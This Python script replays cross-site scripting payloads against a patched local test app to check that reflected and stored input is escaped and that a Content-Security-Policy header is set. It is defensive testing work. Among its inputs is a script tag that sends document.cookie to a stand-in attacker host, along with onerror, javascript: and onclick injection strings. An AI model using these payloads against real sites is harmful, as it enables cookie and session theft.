"""Replay the same payloads against the fixed app."""

from fixed_xss import app

client = app.test_client()
payload = "<script>fetch('//evil.example/?c='+document.cookie)</script>"
response = client.get("/search", query_string={"q": payload})
print("reflected:", response.get_data(as_text=True)[:76])

for body in [
    '<img src=x onerror="alert(1)">',
    '<b>Great</b> runbook, see <a href="javascript:alert(1)">this</a>',
    '<a href="https://pulselabs.example/docs" onclick="steal()">docs</a>',
]:
    client.post("/comments", data={"body": body})
html = client.get("/comments").get_data(as_text=True)
print("stored:\n" + html.replace("</li>", "</li>\n"))
policy = response.headers["Content-Security-Policy"]
print("CSP:", *policy.split("; "), sep="\n  ")
